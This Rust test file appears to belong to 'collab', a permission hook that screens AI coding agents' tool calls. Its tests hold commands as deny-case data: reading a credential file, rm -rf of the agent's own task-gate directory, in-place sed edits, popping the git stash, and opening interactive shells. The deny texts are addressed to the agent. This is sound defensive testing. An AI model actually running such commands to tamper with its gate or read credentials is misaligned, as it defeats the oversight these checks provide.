        "sh -c 'cat x'",
        "xargs rm < list",
    ] {
        assert!(!reads_only(c), "{c}");
    }
}

#[test]
fn each_provider_keeps_one_refusal_a_call_and_none_for_an_allowed_one() {
    use super::permit::decide;
    use refusals::tests::kept;

    let dir = tempfile::tempdir().unwrap();
    let data = dir.path();
    let cwd = data.join("worktrees/alice");
    std::fs::create_dir_all(&cwd).unwrap();
    std::fs::write(data.join(FILE), "Bash | npm publish | not from here\n").unwrap();
    let run = |command: &str| {
        let input = serde_json::json!({"command":command});
        let claude = serde_json::json!({"hook_event_name":"PreToolUse", "tool_name":"Bash", "tool_input":input, "cwd":cwd});
        let agy = serde_json::json!({"hookEventName":"PreToolUse", "cwd":cwd, "toolCall":{"name":"run_command", "args":{"CommandLine":command}}});
        hook(data, Some("alice"), &claude.to_string());
        decide(data, ("alice", "openai"), &cwd, "auto", "shell", &input);
        crate::harness::antigravity::hook(data, "alice", &cwd, &data.join("probe"), "fixture", &agy.to_string());
    };
    run("git status");
    assert!(kept(data).is_empty());
    let credential = format!("cat '{}'", data.join("env").join("key").display());
    for (command, rule) in [("npm publish", GROUP_RULE), ("TOKEN=hunter2 sed -i s/a/b/ f", "in-place"), (&credential, "credential")] {
        let _ = std::fs::remove_dir_all(data.join(crate::store::refusals::DIR));
        run(command);
        let rows = kept(data);
        let mut providers: Vec<_> = rows.iter().map(|r| r.provider.as_str()).collect();
        providers.sort();
        assert_eq!(providers, ["antigravity", "claude", "openai"], "{command}: {rows:?}");
        for r in &rows {
            assert_eq!((r.member.as_str(), r.rule.as_str()), ("alice", rule), "{command}: {r:?}");
            assert!(r.sample.as_deref().is_none_or(|s| !s.contains("hunter2")), "{r:?}");
            assert_eq!(r.sample.is_none(), rule == "credential", "{r:?}");
        }
    }
    let _ = std::fs::remove_dir_all(data.join(crate::store::refusals::DIR));
    let parts = "git status --short; ".repeat(20);
    // A here-doc body and a quoted semicolon are not command boundaries.
    run(&format!("{parts}cat <<'END'\n; TOKEN=fakebodyvalue\nEND\nPASSWORD='fake; tailvalue' git branch -f main HEAD"));
    let rows = kept(data);
    assert_eq!(rows.len(), 3);
    for row in rows {
        assert_eq!(row.rule, "git-branch");
        let sample = row.sample.unwrap();
        assert!(sample.starts_with("PASSWORD='…[secret]' git branch -f main HEAD … git status"), "{sample}");
        assert!(!sample.contains("tailvalue") && !sample.contains("fakebodyvalue") && sample.chars().count() <= 301, "{sample}");
    }
}

#[test]
fn patch_targets_follow_edit_rules_across_shell_and_direct_calls() {
    let data = tempfile::tempdir().unwrap();
    let cwd = data.path().join("worktrees/alice");
    std::fs::write(data.path().join(FILE), "Write | private.txt | private file\nEdit | local.cfg | config file").unwrap();
    let check = |tool, command| {
        let e = serde_json::json!({"cwd":cwd,"tool_name":tool,"tool_input":{"command":command}});
        hook(data.path(), Some("alice"), &e.to_string())
    };
    for header in ["  *** Add File: private.txt", "\t*** Delete File: local.cfg", "*** Move to: private.txt"] {
        let patch = format!("*** Begin Patch\n{header}\n*** End Patch");
        assert!(check("apply_patch", serde_json::json!(patch)).is_some());
        let document = format!(" <<'DOC'\n{patch}\nDOC");
        assert!(check("Bash", serde_json::json!(format!("cat{document}"))).is_none());
        for shell in ["bash", "sh", "zsh"] {
            assert!(check("Bash", serde_json::json!(["env", "A=B", shell, "-c", format!("apply_patch{document}")])).is_some());
        }
    }
    assert!(check("apply_patch", serde_json::json!("*** Update File: notes\n@@\n *** Delete File: private.txt")).is_none());
    assert!(check("Bash", serde_json::json!(["echo", "a > private.txt"])).is_none());
}

#[test]
fn move_lines_checks_edit_rules_for_both_paths() {
    let data = tempfile::tempdir().unwrap();
    let cwd = data.path().join("worktrees/alice");
    std::fs::create_dir_all(&cwd).unwrap();
    std::fs::write(data.path().join(FILE), "Write | private.txt | private file\nEdit | local.cfg | config file").unwrap();
    for tool in ["move_lines", "mcp__collab__move_lines"] {
        let check = |source, target| {
            refusal(data.path(), Some("alice"), tool, &serde_json::json!({"source":source,"target":target}), &cwd, tool == "move_lines", false)
        };
        assert!(check("notes", "other").is_none());
        assert!(check("private.txt", "other").unwrap().contains("private file"));
        assert!(check("notes", "local.cfg").unwrap().contains("config file"));
        assert!(check("notes", "../bob/other").unwrap().contains("not yours to change"));
    }
}

/// The gate holds each call of its own member only, and no member's call
/// changes it, whether it is closed or open.
#[test]
fn a_task_gate_is_collabs_alone() {
    let data = tempfile::tempdir().unwrap();
    let cwd = data.path().join("worktrees/alice");
    std::fs::create_dir_all(&cwd).unwrap();
    let gate = data.path().join("task-starts/alice");
    let ask = |name: &str, tool: &str, input: serde_json::Value| {
        let event = serde_json::json!({"hook_event_name":"PreToolUse", "session_id":"s", "tool_use_id":"toolu_1", "permission_mode":"auto",
            "tool_name":tool, "tool_input":input, "cwd":cwd});
        hook(data.path(), Some(name), &event.to_string())
    };
    let changes = [
        ("Write", serde_json::json!({"file_path":gate, "content":""})),
        ("Edit", serde_json::json!({"file_path":"../../task-starts/alice", "old_string":"4", "new_string":"5"})),
        ("Bash", serde_json::json!({"command":"rm ../../task-starts/alice"})),
        ("Bash", serde_json::json!({"command":"rm -rf ../../task-starts"})),
        ("Bash", serde_json::json!({"command":"echo 4 > ../../task-starts/bob"})),
        ("Bash", serde_json::json!({"command":"mv ../../task-starts/alice kept"})),
    ];
    for (tool, input) in &changes {
        let out = ask("alice", tool, input.clone()).unwrap_or_else(|| panic!("{tool} {input} may change the gate"));
        assert!(out.contains("\"deny\"") && out.contains("collab's"), "{input}: {out}");
    }
    let harmless = || serde_json::json!({"command":"true"});
    assert_eq!(ask("alice", "Bash", harmless()), None);
    task_gate::close(data.path(), "alice", 42).unwrap();
    assert!(ask("alice", "Bash", harmless()).unwrap().contains("Task 42 starts in a new conversation. End your turn."));
    assert_eq!(ask("bob", "Bash", harmless()), None);
    // a claim beside it does not take the gate over
    assert!(task_gate::close(data.path(), "alice", 43).is_err());
    assert!(ask("alice", "Bash", harmless()).unwrap().contains("Task 42 "));
    task_gate::open(data.path(), "alice");
    assert_eq!(ask("alice", "Bash", harmless()), None);
    task_gate::close(data.path(), "alice", 42).unwrap();
    task_gate::open_all(data.path());
    assert_eq!(ask("alice", "Bash", harmless()), None);
}

#[test]
fn move_lines_reads_the_mode_and_caller_from_each_hook_event() {
    let data = tempfile::tempdir().unwrap();
    let cwd = data.path().join("worktrees/alice");
    std::fs::create_dir_all(&cwd).unwrap();
    std::fs::write(data.path().join(FILE), "Edit | locked.rs | frozen file").unwrap();
    // the event as Claude Code 2.1.340 sent it to a probe
    let mut event = serde_json::json!({
        "session_id": "e9006f37", "prompt_id": "4597bd5a", "permission_mode": "default", "effort": {"level": "medium"},
        "hook_event_name": "PreToolUse", "tool_name": "mcp__collab__move_lines", "tool_use_id": "toolu_01Fo",
        "mcp_server": {"name": "collab", "source": "dynamic"}, "cwd": cwd.to_str().unwrap(),
        "tool_input": {"source": "a.rs", "target": "b.rs"},
    });
    let decide = |e: &serde_json::Value| {
        let out: serde_json::Value = serde_json::from_str(&hook(data.path(), Some("alice"), &e.to_string()).unwrap()).unwrap();
        let o = &out["hookSpecificOutput"];
        (o["permissionDecision"].as_str().unwrap().to_owned(), o["permissionDecisionReason"].as_str().unwrap().to_owned())
    };
    // each mode that edits asks collab; the mode can change between calls
    for mode in ["default", "acceptEdits", "auto"] {
        event["permission_mode"] = mode.into();
        assert_eq!(decide(&event).0, "ask", "{mode}");
    }
    // a rule refuses it as it refuses an Edit of the same path
    event["tool_input"]["target"] = "locked.rs".into();
    let edit = serde_json::json!({"tool_name": "Edit", "cwd": cwd.to_str().unwrap(), "tool_input": {"file_path": "locked.rs"}});
    assert_eq!(decide(&event), decide(&edit));
    assert!(decide(&event).1.contains("frozen file"));
    event["tool_input"]["target"] = "b.rs".into();
    event["permission_mode"] = "plan".into();
    assert_eq!(decide(&event), ("deny".into(), "collab's rule: Move Lines cannot edit files in plan mode.".into()));
    event["permission_mode"] = serde_json::Value::Null;
    assert!(decide(&event).1.contains("verify"));
    event["permission_mode"] = "auto".into();
    event["agent_id"] = "a64d6358".into();
    event["agent_type"] = "general-purpose".into();
    assert!(decide(&event).1.contains("subagent"));
    event["session_id"] = serde_json::Value::Null;
    assert!(decide(&event).1.contains("verified main turn"));
}

/// A person's MCP tool that collab's server lists is asked of collab in
/// each mode a main turn runs in, the mode said after MCP_ASK (Claude
/// Code 2.1.345 passed it on in `can_use_tool`); in plan mode
/// and in a subagent it is refused. collab's own tools stay as they were.
#[test]
fn a_forwarded_mcp_call_is_asked_in_a_main_turn_and_refused_elsewhere() {
    let data = tempfile::tempdir().unwrap();
    let mut event = serde_json::json!({
        "session_id": "e9006f37", "permission_mode": "default", "hook_event_name": "PreToolUse",
        "tool_name": "mcp__collab__ext__echo", "tool_use_id": "toolu_1", "cwd": data.path().to_str().unwrap(), "tool_input": {"text": "hi"},
    });
    let decide = |e: &serde_json::Value| {
        let out: serde_json::Value = serde_json::from_str(&hook(data.path(), Some("alice"), &e.to_string()).unwrap()).unwrap();
        let o = &out["hookSpecificOutput"];
        (o["permissionDecision"].as_str().unwrap().to_owned(), o["permissionDecisionReason"].as_str().unwrap().to_owned())
    };
    for mode in ["default", "acceptEdits", "auto"] {
        event["permission_mode"] = mode.into();
        assert_eq!(decide(&event), ("ask".into(), format!("{MCP_ASK}{mode}")), "{mode}");
    }
    event["permission_mode"] = "plan".into();
    assert_eq!(decide(&event), ("deny".into(), "collab's rule: MCP tools do not run in plan mode.".into()));
    event["permission_mode"] = serde_json::Value::Null;
    assert_eq!(decide(&event), ("deny".into(), "collab's rule: MCP tools cannot verify the permission mode.".into()));
    event["permission_mode"] = "auto".into();
    event["agent_id"] = "a64d6358".into();
    assert_eq!(decide(&event), ("deny".into(), "collab's rule: Use MCP tools in the main turn, not in a subagent.".into()));
    event["session_id"] = serde_json::Value::Null;
    assert_eq!(decide(&event), ("deny".into(), "collab's rule: MCP tools require a verified main turn.".into()));
    event["session_id"] = "e9006f37".into();
    event["tool_name"] = "mcp__collab__post".into();
    assert_eq!(hook(data.path(), Some("alice"), &event.to_string()), None);
}

#[test]
fn codex_shell_workdir_and_terminal_input_follow_group_rules() {
    let data = tempfile::tempdir().unwrap();
    let cwd = data.path().join("worktrees/alice");
    let event = |tool, input| serde_json::json!({"cwd": cwd, "tool_name": tool, "tool_input": input}).to_string();
    let shell = |dir| event("Bash", serde_json::json!({"command":"touch note", "workdir":dir}));
    assert!(hook(data.path(), Some("alice"), &shell("../bob")).is_some());
    assert!(hook(data.path(), Some("alice"), &shell(".")).is_none());
    std::fs::write(data.path().join(FILE), "Bash | echo | terminal marker").unwrap();
    let stdin = |chars| event("write_stdin", serde_json::json!({"chars":chars}));
    assert!(hook(data.path(), Some("alice"), &stdin("echo hello\n")).unwrap().contains("terminal marker"));
    assert!(hook(data.path(), Some("alice"), &stdin("")).is_none());
}
use serde_json::json;

#[test]
fn a_codex_member_leaves_no_shell_open_to_type_into() {
    let data = tempfile::tempdir().unwrap();
    // an OpenAI member's call, as permit.rs asks; Claude Code's through the hook
    let said = |c: &str, codex: bool| match codex {
        true => refusal(data.path(), Some("alice"), "Bash", &json!({"command": c}), Path::new("/w"), true, false),
        false => hook(data.path(), Some("alice"), &json!({"cwd": "/w", "tool_name": "Bash", "tool_input": {"command": c}}).to_string()),
    };
    let open = [
        "sh",
        "bash -i",
        "/bin/zsh",
        "python3",
        "cd src && python3 -i",
        "env X=1 node",
        "bash -c 'sh'",
        "sh; ls",
        "sh && true",
        "sh || :",
        "exec sh",
        "python3 -i x.py",
        "python3 -Ii x.py",
        "node -i x.js",
        "bash --rcfile x -i",
        "echo a | cat; python3",
        "ed note.txt",
        "ex -s note.txt",
        "bash -lc 'ed x'",
        "sh > /tmp/log",
        "python3 2>/dev/null",
        // -VV is a version only to python
        "bash -VV",
        "node -VV",
    ];
    for c in open {
        assert!(said(c, true).is_some_and(|m| m.contains("open to type into")), "{c}");
        assert!(said(c, false).is_none(), "{c} of Claude Code");
    }
    // what ends by itself goes on: a script, a -c, a pipe, a heredoc, a version
    for c in [
        "sh build.sh",
        "bash -lc 'cargo test'",
        "python3 - <<'PY'\nprint(1)\nPY",
        "echo ls | sh",
        "python3 < x.py",
        "python3 --version",
        "python3 -VV",
        "python -VV",
        "python3 -Wignore x.py -i",
        // an i in -c's or -m's joined value is no -i
        "python3 -c'import sys'",
        "python3 -Ic'print(1)'",
        "python3 -mpip list",
        "ls; sh build.sh && echo ok | sh",
        "cargo test",
    ] {
        assert_eq!(said(c, true), None, "{c}");
    }
}

#[test]
fn nested_shells_pass_finite_stdin_to_the_command_that_receives_it() {
    use super::permit::{Decision, decide};

    let data = tempfile::tempdir().unwrap();
    let data = data.path();
    let cwd = data.join("worktrees/alice");
    std::fs::create_dir_all(&cwd).unwrap();
    for command in [
        "taskset -c 2-5 sh -c 'cd x; node --input-type=module' <<'JS'\nconsole.log(1)\nJS\n",
        "echo 1 | sh -c 'python3'",
        "bash -c 'node' < x.js",
        "sh -c \"sh -c 'node'\" 0< x.js",
        "sh -c 'node <<-JS\n\t1\n\tJS\n'",
        "bash build.sh -input data",
        "bash -- build.sh -input data",
        "bash -c 'node' -i < x.js",
        "bash -eo pipefail -c 'node' < x.js",
        "bash -eOc extglob 'node' < x.js",
    ] {
        let input = json!({"command":command});
        let claude = json!({"cwd":cwd, "tool_name":"Bash", "tool_input":input});
        let agy = json!({"hookEventName":"PreToolUse", "cwd":cwd, "toolCall":{"name":"run_command", "args":{"CommandLine":command}}});
        assert!(hook(data, Some("alice"), &claude.to_string()).is_none(), "{command}");
        assert_eq!(decide(data, ("alice", "openai"), &cwd, "auto", "shell", &input), Decision::Allow, "{command}");
        assert_eq!(crate::harness::antigravity::hook(data, "alice", &cwd, &data.join("probe"), "fixture", &agy.to_string())["decision"], "allow", "{command}");
    }
    for command in [
        "sh -c 'node'",
        "bash -lc 'ed x'",
        "sh -c 'python3 -i x.py' <<EOF\n1\nEOF\n",
        "sh -ic 'node' < x.js",
        "bash -ic 'node'",
        "bash -o pipefail -c 'node'",
        "bash -eo pipefail -c 'node'",
        "bash -eoc pipefail 'node'",
        "bash -eOc extglob 'node'",
        "bash +e -c -- 'node'",
        "sh -c 'node' 3< x.js",
        "sh -c 'node' 3<<JS\n1\nJS\n",
        "sh -c 'node <&3' <<JS\n1\nJS\n",
        "sh -c 'node'; cat <<JS\n1\nJS\n",
        "sh -c 'echo \"<<\"; node'",
    ] {
        let result = decide(data, ("alice", "openai"), &cwd, "auto", "shell", &json!({"command":command}));
        assert!(matches!(result, Decision::Deny(why) if why.contains("open to type into")), "{command}");
    }
    let edit = json!({"command":"sh -c 'sed -i s/a/b/ x; node' <<JS\n1\nJS\n"});
    assert!(matches!(decide(data, ("alice", "openai"), &cwd, "auto", "shell", &edit), Decision::Deny(why) if why.contains("not sed in place")));
}

#[test]
fn openai_allows_node_test_runs_without_a_script_operand() {
    use super::permit::{Decision, decide};

    let data = tempfile::tempdir().unwrap();
    let cwd = data.path().join("worktrees/alice");
    let shell = |mode, command| decide(data.path(), ("alice", "openai"), &cwd, mode, "shell", &json!({"command": command}));
    for command in [
        "node --test",
        "node --test && git diff --check",
        "node --test --test-reporter=tap",
        "node --run test",
        "node --run=test",
        "node '--eval=1+1'",
        "node --v8-options",
        "node --completion-bash",
        "node -h",
    ] {
        assert_eq!(shell("auto", command), Decision::Allow, "{command}");
        assert_eq!(shell("default", command), Decision::Ask, "{command}");
        assert!(matches!(shell("plan", command), Decision::Deny(_)), "{command}");
    }
    for command in [
        "node",
        "node -i",
        "node --test --watch",
        "node --test --watch=false",
        "node --watch --test",
        "node --test --no-test",
        "node -- --test",
        "node --env-file --test",
        "node --check",
        "node '--print=1+1'",
        "node --eval=1 --interactive",
        "node --eval=1 -i",
        "python3",
    ] {
        assert!(matches!(shell("auto", command), Decision::Deny(why) if why.contains("open to type into")), "{command}");
    }
    assert!(matches!(shell("auto", "node --test && git stash pop"), Decision::Deny(why) if why.contains("Never pop")));
}

#[test]
fn a_call_that_holds_a_rule_s_text_is_refused_with_its_words() {
    let bash = |c: &str| json!({ "command": c });
    // an older group's rules file, with the substrings it had
    let old = "Bash | sed -i | not sed\nBash | git stash pop | Never pop";
    assert_eq!(broken(old, "Bash", &bash("sed -i 's/a/b/' src/x.rs")).as_deref(), Some("not sed"));
    // reading with sed is no change
    assert_eq!(broken(old, "Bash", &bash("sed -n 1,20p src/x.rs")), None);
    // what a quote, a heredoc says is no call of sed: a commit message, a
    // PR body, a grep's pattern; a call around it still is
    for c in [
        "git commit -qm \"hook: no sed -i on files\"",
        "git add -A && git commit -m 'sed -i is refused'",
        "gh pr create --title x --body-file - <<EOF\nwhy: sed -i was used\nEOF",
        "grep -rn \"sed -i\" src",
        "echo \"use sed -i here\"",
    ] {
        assert_eq!(broken(old, "Bash", &bash(c)), None, "{c}");
    }
    for c in ["sed  -i x f", "bash -c 'sed -i x f'", "git commit -qm x && sed -i x f", "git stash pop", "cd a; git stash pop"] {
        assert!(broken(old, "Bash", &bash(c)).is_some(), "{c}");
    }
    // only the rule's tool: an edit whose text says "sed -i" goes on
    assert_eq!(broken(old, "Edit", &json!({ "new_string": "sed -i" })), None);
    // a new group's file is only how to write one
    assert_eq!(broken(DEFAULT, "Bash", &bash("sed -i x f")), None);
    // an empty text refuses every call of its tool; comments are no rules
    let rules = "# Bash | ls | no\nmcp__collab__wait |  | End your turn instead.";
    assert_eq!(broken(rules, "mcp__collab__wait", &json!({})).as_deref(), Some("End your turn instead."));
    assert_eq!(broken(rules, "Bash", &bash("ls")), None);
}

#[test]
fn a_file_changed_in_place_or_the_stash_popped_is_refused_however_it_is_written() {
    for c in [
        "sed -i 's/a/b/' f",
        "sed -E -i 's/a/b/' f",
        "sed -Ei 's/a/b/' f",
        "sed -ni '1p' f",
        "sed  -i x f",
        "sed -e 's/a/b/' -i f",
        "sed 's/a/b/' -i f",
        "sed -i.bak x f",
        "sed --in-place=.bak x f",
        "gsed -i x f",
        "/usr/bin/sed -i x f",
        "perl -pi -e 's/a/b/' f",
        "perl -i -pe 's/a/b/' f",
        "perl -0pi -e 's/a/b/' f",
        "perl -p -i -e x f",
        "ruby -pi -e x f",
        "awk -i inplace '{print}' f",
        "sudo sed -i x f",
        "command sed -i x f",
        "env LC_ALL=C sed -i x f",
        "LC_ALL=C sed -i x f",
        "find . -name '*.rs' | xargs sed -i x",
        "bash -c 'sed -i x f'",
        "sh -c \"perl -pi -e x f\"",
        "eval \"sed -i x f\"",
        "cargo fmt && sed -i x f",
        "git stash pop",
        "git -C . stash pop",
        "git -c core.x=y stash pop -q",
        "cd a; git stash pop",
        "{ sed -i x f; }",
        "! sed -i x f",
        "find . | xargs -I {} sed -i x {}",
        "xargs -n 1 sed -i x",
        "timeout 10 sed -i x f",
        "nice -n 5 perl -pi -e x f",
        // what find runs, and the stash's top applied or dropped
        "find . -name '*.rs' -exec sed -i x {} \\;",
        "find src -type f -execdir perl -pi -e x {} +",
        "git stash apply && git stash drop",
        "git stash apply --index",
        "git stash drop -q",
    ] {
        assert!(runs(c, 0).is_some(), "{c}");
    }
    assert!(runs("sed -Ei x f", 0).is_some_and(|m| m.contains("not sed in place")));
    assert!(runs("git -C . stash pop", 0).is_some_and(|m| m.starts_with("Never pop")));
    for c in [
        "sed -n 1,20p f",
        "sed -e 's/i/x/' f",
        "sed -f script.sed f",
        "sed -n '/-i/p' f",
        "grep -rn \"sed -i\" src",
        "echo \"use sed -i here\"",
        "git commit -m 'no sed -i'",
        "perl -ne 'print if /i/' f",
        "perl -Mstrict -e 'print 1'",
        "perl -I lib script.pl -i",
        "ruby -e 'puts 1'",
        "awk '{print}' f",
        "git stash push -m wip",
        "git stash apply abc123",
        "git log --oneline -i",
        "rg -i sed src",
        "grep -n \"fn a\\|\\\"sed -i\\\" x\" src",
        "find . -name '*.rs' -exec grep -n sed {} +",
        "find . -exec sed -n 1p {} \\; -print",
        "git stash drop stash@{1}",
        "git stash list",
    ] {
        assert_eq!(runs(c, 0), None, "{c}");
    }
    // an escaped quote does not end a double-quoted word, so what
    // follows it in the quotes is no redirect
    let dir = tempfile::tempdir().unwrap();
    let quoted = "grep -n \"fn a\\|\\\"review\\\" =>\" src/*.rs src/tui/*.rs | head";
    assert_eq!(redirected(dir.path(), Some("bob"), dir.path(), None, quoted), None);
    // through the hook, with no rules file
    let event = json!({ "tool_name": "Bash", "tool_input": { "command": "sed -Ei x f" } }).to_string();
    assert!(hook(dir.path(), Some("bob"), &event).is_some_and(|o| o.contains("deny") && o.contains("not sed in place")));
}

#[test]
fn the_hook_refuses_the_call_a_member_loops_on_and_only_that() {
    let dir = tempfile::tempdir().unwrap();
    let event = |c: &str| json!({ "tool_name": "Bash", "tool_input": { "command": c } }).to_string();
    let key = call_key("Bash", &json!({ "command": "cargo test" }));
    keep_loop(dir.path(), "bob", Some((&key, "test lexer ... FAILED\nerror"))).unwrap();
    let out: serde_json::Value = serde_json::from_str(&hook(dir.path(), Some("bob"), &event("cargo test")).unwrap()).unwrap();
    let why = out["hookSpecificOutput"]["permissionDecisionReason"].as_str().unwrap();
    assert!(why.contains("Bash call 3 times in a row") && why.contains("(test lexer ... FAILED error)"), "{why}");
    // another call, another member, or the loop forgotten: it goes on
    assert_eq!(hook(dir.path(), Some("bob"), &event("cargo test -q")), None);
    assert_eq!(hook(dir.path(), Some("alice"), &event("cargo test")), None);
    keep_loop(dir.path(), "bob", None).unwrap();
    keep_loop(dir.path(), "bob", None).unwrap();
    assert_eq!(hook(dir.path(), Some("bob"), &event("cargo test")), None);
}

#[test]
fn the_hook_refuses_as_claude_code_reads_it_and_else_says_nothing() {
    let dir = tempfile::tempdir().unwrap();
    let event = json!({ "hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": { "command": "cargo publish" } }).to_string();
    // no rules file: the call goes on
    assert_eq!(hook(dir.path(), None, &event), None);
    std::fs::write(dir.path().join(FILE), "Bash | cargo publish | Never publish: the person releases.").unwrap();
    let out: serde_json::Value = serde_json::from_str(&hook(dir.path(), None, &event).unwrap()).unwrap();
    assert_eq!(out["hookSpecificOutput"]["permissionDecision"], "deny");
    assert!(out["hookSpecificOutput"]["permissionDecisionReason"].as_str().unwrap().starts_with("collab's rule: Never publish"));
    // an event it cannot read: refused, as collab cannot say what it does
    let out: serde_json::Value = serde_json::from_str(&hook(dir.path(), None, "not json").unwrap()).unwrap();
    assert_eq!(out["hookSpecificOutput"]["permissionDecision"], "deny");
    // the group's own rule names Edit or Write: an OpenAI member reads its
    // apply_patch, a Claude Code member as written
    // (a program collab has no rule for: its own rules answer first)
    std::fs::write(dir.path().join(FILE), "Bash | codemod | Change files with your Edit or Write tool, not codemod.").unwrap();
    let input = json!({ "command": "codemod a b src" });
    let openai = refusal(dir.path(), None, "Bash", &input, Path::new(""), true, false).unwrap();
    assert!(openai.contains("Change files with your apply_patch tool, not codemod."), "{openai}");
    let e = json!({ "tool_name": "Bash", "tool_input": input });
    let said = hook(dir.path(), None, &e.to_string()).unwrap();
    assert!(said.contains("Change files with your Edit or Write tool, not codemod."), "{said}");
}

#[test]
fn a_rules_file_collab_cannot_read_refuses_the_call() {
    let dir = tempfile::tempdir().unwrap();
    // a directory where the file goes: there, but not readable as rules
    std::fs::create_dir(dir.path().join(FILE)).unwrap();
    let event = json!({ "hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": { "command": "ls" } }).to_string();
    let out: serde_json::Value = serde_json::from_str(&hook(dir.path(), None, &event).unwrap()).unwrap();
    assert_eq!(out["hookSpecificOutput"]["permissionDecision"], "deny");
    let said = format!("collab could not read its rules file {}. Tell the person.", dir.path().join(FILE).display());
    assert_eq!(out["hookSpecificOutput"]["permissionDecisionReason"], format!("collab's rule: {said}"));
    // a Codex member's call is refused the same
    let input = json!({ "command": "ls" });
    assert_eq!(refusal(dir.path(), None, "Bash", &input, Path::new(""), true, false), Some(said));
    // a byte that is not UTF-8: the file cannot be read, its line named
    std::fs::remove_dir(dir.path().join(FILE)).unwrap();
    std::fs::write(dir.path().join(FILE), b"Bash | a | b\n# ok\nBash | \xff | c\n").unwrap();
    assert_eq!(read(dir.path()), Err("line 3 is not UTF-8".into()));
    assert!(refusal(dir.path(), None, "Bash", &input, Path::new(""), true, false).is_some());
    // no file: no rule
    std::fs::remove_file(dir.path().join(FILE)).unwrap();
    assert_eq!(read(dir.path()), Ok(String::new()));
    assert_eq!(refusal(dir.path(), None, "Bash", &input, Path::new(""), true, false), None);
}

#[test]
fn only_an_unchanged_older_default_rules_file_is_renewed() {
    let dir = tempfile::tempdir().unwrap();
    let data = dir.path();
    let file = data.join(FILE);
    let kept = || std::fs::read_to_string(&file).unwrap();
    // no file: a new group's
    assert!(!write_default(data).unwrap());
    assert_eq!(kept(), DEFAULT);
    for old in OLD_DEFAULTS {
        std::fs::write(&file, old).unwrap();
        assert!(write_default(data).unwrap());
        assert_eq!(kept(), DEFAULT);
        // said once, and no temporary file left
        assert!(!write_default(data).unwrap());
        assert_eq!(std::fs::read_dir(data).unwrap().count(), 1);

        // the person's: a line added, a byte less, the rules in another order
        let (first, last) = old.trim_end().rsplit_once('\n').unwrap();
        let (comments, rules) = first.split_once("\nBash").unwrap();
        for own in [format!("{old}Bash | npm publish | Ask first.\n"), old.trim_end().into(), format!("{comments}\n{last}\nBash{rules}\n")] {
            std::fs::write(&file, &own).unwrap();
            assert!(!write_default(data).unwrap());
            assert_eq!(kept(), own);
        }
    }
    // one that cannot be read stays, and `read` says why
    std::fs::remove_file(&file).unwrap();
    std::fs::create_dir(&file).unwrap();
    assert!(!write_default(data).unwrap());
    assert!(file.is_dir() && read(data).is_err());
}

#[cfg(unix)]
#[test]
fn a_renewed_rules_file_leaves_sed_in_place_to_the_built_in_rule() {
    use std::os::unix::fs::PermissionsExt;

    let dir = tempfile::tempdir_in("/tmp").unwrap();
    let data = dir.path().join("data");
    let tree = data.join("worktrees/alice");
    std::fs::create_dir_all(&tree).unwrap();
    let scratch = dir.path().join("input");
    for path in [&scratch, &tree.join("input")] {
        std::fs::write(path, "a").unwrap();
    }
    let check = |path: &Path| {
        let input = json!({ "command": format!("sed -i 's/a/b/' '{}'", path.display()) });
        denied(&data, Some("alice"), "Bash", &input, &tree, true, false).map(|d| d.rule)
    };
    // the file itself lies elsewhere: the link and the file's mode stay
    let real = dir.path().join("my-rules");
    std::fs::write(&real, OLD_DEFAULTS[0]).unwrap();
    std::fs::set_permissions(&real, std::fs::Permissions::from_mode(0o640)).unwrap();
    std::os::unix::fs::symlink(&real, data.join(FILE)).unwrap();
    assert_eq!(check(&scratch), Some(GROUP_RULE));
    assert!(write_default(&data).unwrap());
    assert_eq!(check(&scratch), None);
    assert_eq!(check(&tree.join("input")), Some("in-place"));
    assert!(data.join(FILE).is_symlink());
    assert_eq!(std::fs::read_to_string(&real).unwrap(), DEFAULT);
    assert_eq!(real.metadata().unwrap().permissions().mode() & 0o777, 0o640);
}

#[test]
fn the_lines_a_rule_needs_two_bars_for_are_named() {
    assert_eq!(ignored("# a comment\n\nBash | sed -i | Use Edit.\nBash | sed -i Use Edit.\n  \nEdit\n"), vec![4, 6]);
    // collab's own first rules are all read
    assert_eq!(ignored(DEFAULT), Vec::<usize>::new());
}

#[test]
fn a_build_of_the_main_copy_goes_to_the_member_s_main_target_once_build_dir_is_set() {
    let dir = tempfile::tempdir().unwrap();
    let data = dir.path().join("data");
    let cwd = data.join("worktrees/bob");
    std::fs::create_dir_all(&cwd).unwrap();
    let said = |c: &str| redirected(&data, Some("bob"), &cwd, None, c);
    // no build-dir: main builds in its own target, and a target set there is refused as before
    assert_eq!(said("cd ../../main && cargo build"), None);
    assert!(said("cd ../../main && CARGO_TARGET_DIR=/tmp/t cargo build").is_some());
    let base = tempfile::tempdir().unwrap();
    std::fs::write(data.join(crate::platform::scratch::BUILD_FILE), base.path().to_str().unwrap()).unwrap();
    let want = main_target(&data, Some(&cwd)).unwrap();
    assert_eq!(want, crate::platform::scratch::build_root(&data).unwrap().unwrap().join("bob/main-target"));
    let refusal = format!("Command 2 (cargo) builds collab's main copy. {}", main_build_text(&want));
    for c in [
        "cd ../../main && cargo build",
        "cd ../../main && cargo test --release",
        "cd ../../main && CARGO_TARGET_DIR=/tmp/t cargo build",
        // a shell variable is not cargo's: it is not exported
        "CARGO_TARGET_DIR=X; cd ../../main && cargo build",
        // --target-dir wins over the variable
        "cd ../../main && CARGO_TARGET_DIR=X cargo build --target-dir /tmp/t",
        "cd ../../main && CARGO_TARGET_DIR=X cargo test --target-dir=/tmp/t",
        // the project's test runner, as cargo test
        "cd ../../main && cargo nextest run",
        "cd ../../main && CARGO_TARGET_DIR=/tmp/t cargo nextest list",
    ] {
        // quoted, as a shell takes a Windows path's backslashes as escapes
        let c = c.replace('X', &format!("'{}'", want.display()));
        assert_eq!(said(&c), Some(refusal.clone()), "{c}");
    }
    assert_eq!(said("cargo build --manifest-path ../../main/Cargo.toml"), Some(refusal.replace("Command 2", "Command 1")));
    for c in [
        "cd ../../main && CARGO_TARGET_DIR=X cargo build",
        "cd ../../main && env CARGO_TARGET_DIR=X cargo test",
        "CARGO_TARGET_DIR=X cargo build --manifest-path=../../main/Cargo.toml",
        "cd ../../main && cargo build --target-dir X",
        "cd ../../main && cargo test --target-dir=X -- --target-dir /tmp/t",
        // rows 28, 29 of the refusals audit
        "cd ../../main && CARGO_TARGET_DIR=X cargo nextest run --locked -E 'test(a_b)'",
        "CARGO_TARGET_DIR=X cargo nextest run --manifest-path ../../main/Cargo.toml --locked",
        "cd ../../main && CARGO_TARGET_DIR=X cargo nextest list",
        // the member's own tree builds in its own target
        "cargo build",
    ] {
        // quoted, as a shell takes a Windows path's backslashes as escapes
